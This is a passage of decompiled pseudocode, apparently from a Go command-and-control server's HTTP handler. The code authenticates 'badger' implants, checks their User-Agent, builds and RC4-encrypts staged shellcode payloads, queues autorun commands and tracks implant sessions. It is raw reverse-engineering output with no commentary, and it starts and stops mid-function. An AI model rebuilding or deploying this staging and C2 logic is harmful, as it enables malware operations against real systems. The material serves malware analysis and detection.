    v38 = v314;
    v31 = 0;
    v39 = 0;
    v32 = 0;
    v33 = 0;
    v34 = 0;
    v35 = 0;
    v36 = nullptr;
    v37 = 0;
  }
  v273 = v36;
  v340 = v32;
  v274 = v31;
  v276 = v39;
  v342 = v33;
  v275 = v34;
  v341 = v35;
  v339 = v37;
  v272 = v28;
  v338 = v27;
  v40 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v40 != 0 )
  {
    v314 = v38;
    v253 = v29;
    v252 = v30;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v40);
    v29 = v253;
    v30 = v252;
    v38 = v314;
    v28 = v272;
    v27 = v338;
  }
  badger_post_data = main.extract_badger_post_data(v38, v30, v29, v27, v28);
  if ( badger_post_data == nullptr )
    goto LABEL_200;
  v316 = main.parsePivotLoop((__int64)badger_post_data, 0, 0);
  v230 = v42;
  v312 = v43;
  v250 = v44;
  memset(&v384[160], 0, 160);
  v378 = 0;
  v379 = 0;
  v380 = 0;
  v381 = 0;
  v467 = main.parse_badger_entry(v316);
  qmemcpy(v227, v467._8, sizeof(v227));
  qmemcpy(&v384[160], v227, 160);
  v378 = *(_OWORD *)&v467._8[20];
  v379 = *(_OWORD *)&v467._8[22];
  v380 = *(_OWORD *)&v467._8[24];
  v381 = *(_OWORD *)&v467._8[26];
  qmemcpy(v384, v227, 160);
  v374 = *(_OWORD *)&v467._8[20];
  v375 = *(_OWORD *)&v467._8[22];
  v376 = *(_OWORD *)&v467._8[24];
  v377 = *(_OWORD *)&v467._8[26];
  qmemcpy(v383, v227, sizeof(v383));
  v370 = *(_OWORD *)&v467._8[20];
  v371 = *(_OWORD *)&v467._8[22];
  v372 = *(_OWORD *)&v467._8[24];
  v373 = *(_OWORD *)&v467._8[26];
  if ( v467._8[30] != 0 )
    goto LABEL_200;
  v246 = v467._7;
  v284 = v467._2;
  v283 = v467._6;
  data = (uint8 *)v467._5;
  v279 = v227[29];
  v346 = v227[28];
  v282 = v467._4;
  v363 = v467._3;
  v45 = main.verifyBadgerEntryAuth((__int64)v385, v227[28], v227[29]);
  switch ( v246 )
  {
    case 1LL:
      if ( v45 != 0 )
      {
        v468.str = (uint8 *)"User-Agent";
        v468.len = 10;
        v417 = `net/textproto.MIMEHeader.Get`(v387->Header, v468);
        len = v385->useragent.len;
        if ( v417.len == len && (unsigned __int8)runtime.memequal(v385->useragent.str, v417.str, len) != 0 )
          goto LABEL_65;
        v366 = 0;
        v47 = runtime.convTstring(v346, v279);
        *(_QWORD *)&v366 = &RTYPE_string;
        *((_QWORD *)&v366 + 1) = v47;
        v418 = fmt.Sprintf("New badger (%s) connected with unregistered User-Agent", 54, &v366, 1, 1);
        main.deauth_badger_handler(v404.tab, v404.data, v387, v418._0, v418._1, 1);
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v48 = byte_B89828;
        v49 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v49 != 0 )
        {
          v231 = v48;
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v49);
          v50 = v231 == 0;
        }
        else
        {
          v50 = v48 == 0;
        }
        if ( v50 )
        {
LABEL_65:
          v447 = main.checkHeaderIp(v387);
          v225 = v447._0;
          v226 = v447._1;
          if ( v447._1 == 0 )
          {
            v464 = net.SplitHostPort(v387->RemoteAddr.str, v387->RemoteAddr.len);
            v225 = v464._0;
            v226 = v464._1;
            if ( v464._4 != 0 )
            {
              v226 = 0;
              v225 = 0;
            }
          }
          v465 = main.process_badger_authentication(
                   v230,
                   v312,
                   v250,
                   v225,
                   v226,
                   v338,
                   v272,
                   v385,
                   v316,
                   v383[0],
                   v383[1],
                   v383[2],
                   v383[3],
                   v383[4],
                   v383[5],
                   v383[6],
                   v383[7],
                   v383[8],
                   v383[9],
                   v383[10],
                   v383[11],
                   v383[12],
                   v383[13],
                   v383[14],
                   v383[15],
                   v383[16],
                   v383[17],
                   v383[18],
                   v383[19]);
          if ( LOBYTE(v465._6) != 0 )
          {
            v298 = (void *)v465._2;
            v239 = v465._3;
            v344 = v465._0;
            v277 = v465._1;
            v347 = v465._4;
            v280 = v465._5;
            main.x_forwarded_for_logger(v465._2, v465._3, v387);
            v419 = runtime.concatstring3(v290, v340, v274, v344, v277, v342, v276);
            v332 = v419._0;
            v265 = v419._1;
            v331 = (*((__int64 (__golang **)(void *))v404.tab + 3))(v404.data);
            v420 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
            data = (uint8 *)v420._0;
            v284 = v420._1;
            `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
            v362 = (string *)`p_[1]string`;
            (*`p_[1]string`)[0].len = 9;
            (*`p_[1]string`)[0].str = (uint8 *)"text/html";
            v51 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v331, data, v284);
            v51[1] = &unk_1;
            v51[2] = &unk_1;
            if ( dword_B89DB0 != 0 )
            {
              v53 = runtime.gcWriteBarrier2();
              v52 = v362;
              *v53 = v362;
              v53[1] = *v51;
            }
            else
            {
              v52 = v362;
            }
            *v51 = v52;
            if ( v273 != nullptr )
            {
              if ( v273 != &`RTYPE_map[string]interface {}` )
                runtime.panicdottypeE(v273, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
              memset(v382, 0, sizeof(v382));
              runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v339, v382);
              while ( v382[0] != 0 )
              {
                v260 = *(RTYPE **)v382[1];
                v208 = *((__int64 (__golang **)(void *))v404.tab + 3);
                v320 = *(uint8 ***)(v382[1] + 8LL);
                v324 = *(_QWORD *)v382[0];
                v264 = *(_QWORD *)(v382[0] + 8LL);
                v209 = v208(v404.data);
                if ( v260 != &RTYPE_string )
                  runtime.panicdottypeE(v260, &RTYPE_string, &`RTYPE_interface {}`);
                v330 = v209;
                v237 = (__int64)v320[1];
                v296 = *v320;
                v443 = `net/textproto.CanonicalMIMEHeaderKey`(v324, v264);
                data = (uint8 *)v443._0;
                v284 = v443._1;
                v403 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
                (*v403)[0].len = v237;
                if ( dword_B89DB0 != 0 )
                {
                  v211 = runtime.gcWriteBarrier1();
                  v210 = v296;
                  *v211 = v296;
                }
                else
                {
                  v210 = v296;
                }
                v350 = (string *)v403;
                (*v403)[0].str = v210;
                v212 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v330, data, v284);
                v212[1] = &unk_1;
                v212[2] = &unk_1;
                if ( dword_B89DB0 != 0 )
                {
                  v214 = runtime.gcWriteBarrier2();
                  v213 = v350;
                  *v214 = v350;
                  v214[1] = *v212;
                }
                else
                {
                  v213 = v350;
                }
                *v212 = v213;
                runtime.mapiternext(v382);
              }
            }
            v458 = runtime.stringtoslicebyte(0);
            v462 = ((_3__QWORDs (__golang *)(void *, _QWORD, _QWORD, _QWORD))*((_QWORD *)v404.tab + 4))(
                     v404.data,
                     v458._0,
                     v458._1,
                     v458._2);
            if ( v462._1 != 0 )
            {
              v448 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v462._1 + 24LL))(v462._2);
              v366 = 0;
              v201 = runtime.convTstring(v448._0, v448._1);
              *(_QWORD *)&v366 = &RTYPE_string;
              *((_QWORD *)&v366 + 1) = v201;
              v442 = fmt.Sprintf("Websocket error: %s", 19, &v366, 1, 1);
              v284 = v442._1;
              data = (uint8 *)v442._0;
              v402 = (`struct { F uintptr; .autotmp_279 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_279 string }`);
              v402->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func1`;
              v402->.autotmp_279.len = v284;
              if ( dword_B89DB0 != 0 )
              {
                v203 = runtime.gcWriteBarrier1();
                v202 = data;
                *v203 = data;
              }
              else
              {
                v202 = data;
              }
              v402->.autotmp_279.str = v202;
              runtime.newproc(v402);
            }
            if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
              `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v204 = qword_B59A70;
            v305 = qword_B59A70;
            v205 = qword_B59A78;
            v244 = qword_B59A78;
            v206 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
            if ( (_DWORD)v206 != 0 )
            {
              `sync.(*Mutex).unlockSlow`(&stru_B898E8, v206);
              v204 = v305;
              v205 = v244;
            }
            v207 = 0;
            while ( v207 < v205 )
            {
              v256 = v207;
              main.parse_bgr_cmd(
                (__int64)"autoruns",
                8,
                v298,
                v239,
                *(const char **)(v204 + 16 * v207),
                *(_QWORD *)(v204 + 16 * v207 + 8),
                v347,
                v280,
                0);
              v207 = v256 + 1;
              v204 = v305;
              v205 = v244;
            }
            runtime.newproc(off_8956D0);
          }
          else
          {
            main.returnError((__int64)v404.tab, (__int64)v404.data);
          }
        }
        return;
      }
LABEL_200:
      main.root_uri_handler(v404.tab, v404.data);
      return;
    case 2LL:
      if ( v45 == 0 )
        goto LABEL_200;
      runtime.newproc(off_8955F8);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v54 = runtime.mapaccess1_faststr(
              &`RTYPE_map[string]interface {}`,
              qword_B59100,
              v385->this_c2_id.str,
              v385->this_c2_id.len);
      v55 = *(RTYPE **)v54;
      v56 = *(RTYPE **)v54 == &`RTYPE_map[string]interface {}` ? *(void **)(v54 + 8) : nullptr;
      v302 = v56;
      v57 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v57 != 0 )
      {
        v281 = v55;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v57);
        v58 = v281 == &`RTYPE_map[string]interface {}`;
        v56 = v302;
      }
      else
      {
        v58 = v55 == &`RTYPE_map[string]interface {}`;
      }
      if ( !v58 )
        goto LABEL_200;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v56 = v302;
      }
      v59 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v56, "stager", 6);
      v60 = *(RTYPE **)v59;
      if ( *(RTYPE **)v59 == &`RTYPE_map[string]interface {}` )
        v61 = *(_QWORD *)(v59 + 8);
      else
        v61 = 0;
      v299 = v61;
      v62 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v62 != 0 )
      {
        v281 = v60;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v62);
        v63 = v281 == &`RTYPE_map[string]interface {}`;
        v61 = v299;
      }
      else
      {
        v63 = v60 == &`RTYPE_map[string]interface {}`;
      }
      if ( !v63 )
      {
        v366 = 0;
        v91 = runtime.convTstring(v385->this_c2_id.str, v385->this_c2_id.len);
        *(_QWORD *)&v366 = &RTYPE_string;
        *((_QWORD *)&v366 + 1) = v91;
        v427 = fmt.Sprintf("No stage configured for: %s", 27, &v366, 1, 1);
        v284 = v427._1;
        data = (uint8 *)v427._0;
        v391 = (`struct { F uintptr; .autotmp_283 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_283 string }`);
        v391->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func7`;
        v391->.autotmp_283.len = v284;
        if ( dword_B89DB0 == 0 )
        {
          v89 = data;
          goto LABEL_143;
        }
        goto LABEL_142;
      }
      if ( v284 != 0 )
        v64 = &unk_84C120;
      else
        v64 = &unk_84C11D;
      v349 = v64;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v61 = v299;
      }
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v61, "stage_count", 11)._1 != 0 )
      {
        v66 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v299, "stage_count", 11);
        if ( *(RTYPE **)v66 != &RTYPE_int )
          runtime.panicdottypeE(*(_QWORD *)v66, &RTYPE_int, &`RTYPE_interface {}`);
        v65 = **(_QWORD **)(v66 + 8);
      }
      else
      {
        v65 = 0;
      }
      v240 = v65;
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v299, "profile", 7)._1 != 0 )
      {
        v69 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v299, "profile", 7);
        if ( (RTYPE *)*v69 != &RTYPE_string )
          runtime.panicdottypeE(*v69, &RTYPE_string, &`RTYPE_interface {}`);
        v70 = v69[1];
        v68 = *(void **)v70;
        v67 = *(_QWORD *)(v70 + 8);
      }
      else
      {
        v67 = 0;
        v68 = nullptr;
      }
      v71 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v71 != 0 )
      {
        v242 = v67;
        v301 = v68;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v71);
        v67 = v242;
        v68 = v301;
      }
      if ( v240 == 0 )
      {
        runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v302, "stager", 6);
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v84 = (_QWORD *)runtime.mapassign_faststr(
                          &`RTYPE_map[string]interface {}`,
                          qword_B59100,
                          v385->this_c2_id.str,
                          v385->this_c2_id.len);
        *v84 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v86 = runtime.gcWriteBarrier2();
          v85 = v302;
          *v86 = v302;
          v86[1] = (void *)v84[1];
        }
        else
        {
          v85 = v302;
        }
        v84[1] = v85;
        v87 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v87 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v87);
        v366 = 0;
        v88 = runtime.convTstring(v385->this_c2_id.str, v385->this_c2_id.len);
        *(_QWORD *)&v366 = &RTYPE_string;
        *((_QWORD *)&v366 + 1) = v88;
        v426 = fmt.Sprintf("Stage count is zero: %s", 23, &v366, 1, 1);
        v284 = v426._1;
        data = (uint8 *)v426._0;
        v391 = (`struct { F uintptr; .autotmp_283 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_280 string }`);
        v391->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func3`;
        v391->.autotmp_283.len = v284;
        if ( dword_B89DB0 == 0 )
        {
          v89 = data;
LABEL_143:
          v391->.autotmp_283.str = v89;
          runtime.newproc(v391);
          goto LABEL_200;
        }
LABEL_142:
        v90 = runtime.gcWriteBarrier1();
        v89 = data;
        *v90 = data;
        goto LABEL_143;
      }
      if ( v67 == 0 )
        goto LABEL_200;
      v72 = *(_WORD *)v349 != 14456 || v349[2] != 54;
      v466 = main.shc_config_builder(v68, v67, 1u, 0, 0, 0, 0, v72, 3);
      if ( v466._7 == 0 )
      {
        runtime.newproc(off_895600);
        goto LABEL_200;
      }
      v241 = v466._7;
      v300 = v466._6;
      v247 = v466._5;
      v307 = v466._4;
      if ( *(_WORD *)v349 == 14456 && v349[2] == 54 )
      {
        v73 = (_QWORD *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]map[string][]uint8`,
                          qword_B59158,
                          "stage_core_rtl",
                          14);
        v74 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v73, &unk_84C11D, 3);
        v421 = main.convert_shellcode(*v74, v74[1], v74[2], 0);
        runtime.concatstring4(v289, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v307, v247, v300, v241, v421._0, v421._1);
      }
      else
      {
        v76 = (_QWORD *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]map[string][]uint8`,
                          qword_B59158,
                          "stage_core_stealth_rtl",
                          22);
        v77 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v76, &unk_84C120, 3);
        v422 = main.convert_shellcode(*v77, v77[1], v77[2], 0);
        runtime.concatstring4(v288, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v307, v247, v300, v241, v422._0, v422._1);
      }
      strings.Replace(2, 0, v75, &unk_84BFF9, 0, -1);
      v451 = runtime.stringtoslicebyte(v287);
      v308 = (uint8 *)v451._0;
      v248 = v451._2;
      v79 = `encoding/hex.Decode`(v451._0, v451._1, v78, v248, v248);
      if ( v248 < v79 )
        runtime.panicSliceAcap(v79, v80, v79);
      if ( v80 == 0 )
      {
        v452 = main.rc4EncryptDllToBytes(v308, v79, v248, qword_B59A30, qword_B59A38, qword_B59A40);
        v269 = v452._1;
        v423 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v452._0, v452._1, v452._2);
        v424 = runtime.concatstring3(v286, v340, v274, v423._0, v423._1, v342, v276);
        v345 = v424._0;
        v278 = v424._1;
        v329 = (*((__int64 (__golang **)(void *))v404.tab + 3))(v404.data);
        v425 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
        data = (uint8 *)v425._0;
        v284 = v425._1;
        v390 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
        v361 = (string *)v390;
        (*v390)[0].len = 9;
        (*v390)[0].str = (uint8 *)"text/html";
        v81 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v329, data, v284);
        v81[1] = &unk_1;
        v81[2] = &unk_1;
        if ( dword_B89DB0 != 0 )
        {
          v83 = runtime.gcWriteBarrier2();
          v82 = v361;
          *v83 = v361;
          v83[1] = *v81;
        }
        else
        {
          v82 = v361;
        }
        *v81 = v82;
        if ( v273 != nullptr )
        {
          if ( v273 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(v273, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          memset(v382, 0, sizeof(v382));
          runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v339, v382);
          while ( v382[0] != 0 )
          {
            v259 = *(RTYPE **)v382[1];
            v194 = *((__int64 (__golang **)(void *))v404.tab + 3);
            v319 = *(uint8 ***)(v382[1] + 8LL);
            v323 = *(_QWORD *)v382[0];
            v263 = *(_QWORD *)(v382[0] + 8LL);
            v195 = v194(v404.data);
            if ( v259 != &RTYPE_string )
              runtime.panicdottypeE(v259, &RTYPE_string, &`RTYPE_interface {}`);
            v328 = v195;
            v236 = (__int64)v319[1];
            v295 = *v319;
            v441 = `net/textproto.CanonicalMIMEHeaderKey`(v323, v263);
            data = (uint8 *)v441._0;
            v284 = v441._1;
            v401 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
            (*v401)[0].len = v236;
            if ( dword_B89DB0 != 0 )
            {
              v197 = runtime.gcWriteBarrier1();
              v196 = v295;
              *v197 = v295;
            }
            else
            {
              v196 = v295;
            }
            v351 = (string *)v401;
            (*v401)[0].str = v196;
            v198 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v328, data, v284);
            v198[1] = &unk_1;
            v198[2] = &unk_1;
            if ( dword_B89DB0 != 0 )
            {
              v200 = runtime.gcWriteBarrier2();
              v199 = v351;
              *v200 = v351;
              v200[1] = *v198;
            }
            else
            {
              v199 = v351;
            }
            *v198 = v199;
            runtime.mapiternext(v382);
          }
        }
        v457 = runtime.stringtoslicebyte(0);
        v461 = ((_3__QWORDs (__golang *)(void *, _QWORD, _QWORD, _QWORD))*((_QWORD *)v404.tab + 4))(
                 v404.data,
                 v457._0,
                 v457._1,
                 v457._2);
        if ( v461._1 != 0 )
        {
          v446 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v461._1 + 24LL))(v461._2);
          v366 = 0;
          v181 = runtime.convTstring(v446._0, v446._1);
          *(_QWORD *)&v366 = &RTYPE_string;
          *((_QWORD *)&v366 + 1) = v181;
          v439 = fmt.Sprintf("Websocket error: %s", 19, &v366, 1, 1);
          v284 = v439._1;
          data = (uint8 *)v439._0;
          v399 = (`struct { F uintptr; .autotmp_281 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_281 string }`);
          v399->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func4`;
          v399->.autotmp_281.len = v284;
          if ( dword_B89DB0 != 0 )
          {
            v183 = runtime.gcWriteBarrier1();
            v182 = data;
            *v183 = data;
          }
          else
          {
            v182 = data;
          }
          v399->.autotmp_281.str = v182;
          runtime.newproc(v399);
        }
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v359 = runtime.convT64(v240 - 1);
        v184 = (_QWORD *)runtime.mapaccess1_faststr(
                           &`RTYPE_map[string]interface {}`,
                           qword_B59100,
                           v385->this_c2_id.str,
                           v385->this_c2_id.len);
        if ( (RTYPE *)*v184 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*v184, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v185 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v184[1], "stager", 6);
        if ( (RTYPE *)*v185 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*v185, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v186 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v185[1], "stage_count", 11);
        *v186 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v188 = runtime.gcWriteBarrier2();
          v187 = v359;
          *v188 = (void *)v359;
          v188[1] = (void *)v186[1];
        }
        else
        {
          v187 = v359;
        }
        v186[1] = v187;
        v189 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v189 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v189);
        v368 = 0;
        v369 = 0;
        v190 = runtime.convTstring(v349, 3);
        *(_QWORD *)&v368 = &RTYPE_string;
        *((_QWORD *)&v368 + 1) = v190;
        v191 = runtime.convT64(v269);
        *(_QWORD *)&v369 = &RTYPE_int;
        *((_QWORD *)&v369 + 1) = v191;
        v440 = fmt.Sprintf("Staged %s [%d bytes]", 20, &v368, 2, 2);
        v284 = v440._1;
        data = (uint8 *)v440._0;
        v400 = (`struct { F uintptr; .autotmp_282 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_282 string }`);
        v400->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func5`;
        v400->.autotmp_282.len = v284;
        if ( dword_B89DB0 != 0 )
        {
          v193 = runtime.gcWriteBarrier1();
          v192 = data;
          *v193 = data;
        }
        else
        {
          v192 = data;
        }
        v400->.autotmp_282.str = v192;
        runtime.newproc(v400);
      }
      break;
    case 3LL:
    case 4LL:
      v453 = strings.genSplit(v346, v279, &unk_910A90, 1, 0, -1);
      v223 = v453._1;
      v232 = v453._1;
      v360 = (__int64 *)v453._0;
      v233 = v453._2;
      v92 = (__int64 *)v453._0;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v92 = v360;
        v223 = v232;
      }
      if ( v223 == 0 )
        runtime.panicIndex(0, 0, 0);
      v224 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v92, v92[1])._1;
      v93 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v93 != 0 )
      {
        v228 = v224;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v93);
        v224 = v228;
      }
      if ( v224 != 0 )
      {
        v469.str = (uint8 *)"User-Agent";
        v469.len = 10;
        v428 = `net/textproto.MIMEHeader.Get`(v387->Header, v469);
        v94 = v385->useragent.len;
        if ( v428.len != v94 || (unsigned __int8)runtime.memequal(v385->useragent.str, v428.str, v94) == 0 )
        {
          v366 = 0;
          v95 = runtime.convTslice(v360, v232, v233);
          *(_QWORD *)&v366 = &`RTYPE_[]string`;
          *((_QWORD *)&v366 + 1) = v95;
          v429 = fmt.Sprintf("Authenticated badger (%s) connected with unregistered User-Agent", 64, &v366, 1, 1);
          main.deauth_badger_handler(v404.tab, v404.data, v387, v429._0, v429._1, 1);
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
          v96 = byte_B89828;
          v97 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v97 != 0 )
          {
            v231 = v96;
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v97);
            v98 = v231 == 0;
          }
          else
          {
            v98 = v96 == 0;
          }
          if ( !v98 )
            return;
        }
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v99 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
        if ( (RTYPE *)*v99 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*v99, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v100 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v99[1], "b_cookie", 8);
        v101 = *(RTYPE **)v100;
        v102 = *(_QWORD *)(v100 + 8);
        v103 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v103 != 0 )
        {
          v304 = v102;
          v243 = v101;
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v103);
          v101 = v243;
          v102 = v304;
        }
        v104 = v232;
        if ( v232 <= 1 )
          runtime.panicIndex(1, v102, 1);
        v105 = v360;
        v106 = v360[3];
        v365[0] = v360[2];
        v365[1] = v106;
        if ( v101 == &RTYPE_string )
        {
          if ( (unsigned __int8)runtime.efaceeq(v101, v102, v365) != 0 )
          {
            v107 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
            if ( (_DWORD)v107 != 0 )
              `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v454 = (time.Time)time.Now(v107);
            v367 = v454;
            if ( (v454.wall & 0x8000000000000000LL) != 0LL )
            {
              v367.ext = ((2 * v454.wall) >> 31) + 0xDD7B17F80LL;
              v367.wall = v367.wall & 0x3FFFFFFF;
            }
            v367.loc = nullptr;
            v470.wall = v367.wall;
            v470.ext = v367.ext;
            v470.loc = nullptr;
            v406.str = (uint8 *)"01-02-2006 15:04:05";
            v406.len = 19;
            v430 = time.Time.Format(v470, v406);
            v359 = runtime.convTstring(v430.str, v430.len);
            v108 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v108 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v108, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v109 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v108[1], "b_seen", 6);
            *v109 = &RTYPE_string;
            if ( dword_B89DB0 != 0 )
            {
              v111 = runtime.gcWriteBarrier2();
              v110 = v359;
              *v111 = (void *)v359;
              v111[1] = (void *)v109[1];
            }
            else
            {
              v110 = v359;
            }
            v109[1] = v110;
            v359 = runtime.convTstring(v385->this_c2.str, v385->this_c2.len);
            v112 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v112 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v112, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v113 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v112[1], "b_c2", 4);
            *v113 = &RTYPE_string;
            if ( dword_B89DB0 != 0 )
            {
              v115 = runtime.gcWriteBarrier2();
              v114 = v359;
              *v115 = (void *)v359;
              v115[1] = (void *)v113[1];
            }
            else
            {
              v114 = v359;
            }
            v113[1] = v114;
            v359 = runtime.convTstring(v385->this_c2_id.str, v385->this_c2_id.len);
            v116 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v116 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v116, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v117 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116[1], "b_c2_id", 7);
            *v117 = &RTYPE_string;
            if ( dword_B89DB0 != 0 )
            {
              v119 = runtime.gcWriteBarrier2();
              v118 = v359;
              *v119 = (void *)v359;
              v119[1] = (void *)v117[1];
            }
            else
            {
              v118 = v359;
            }
            v117[1] = v118;
            v120 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v120 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v120, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v121 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v120[1], "dead", 4);
            *v121 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v122 = (void *)v121[1];
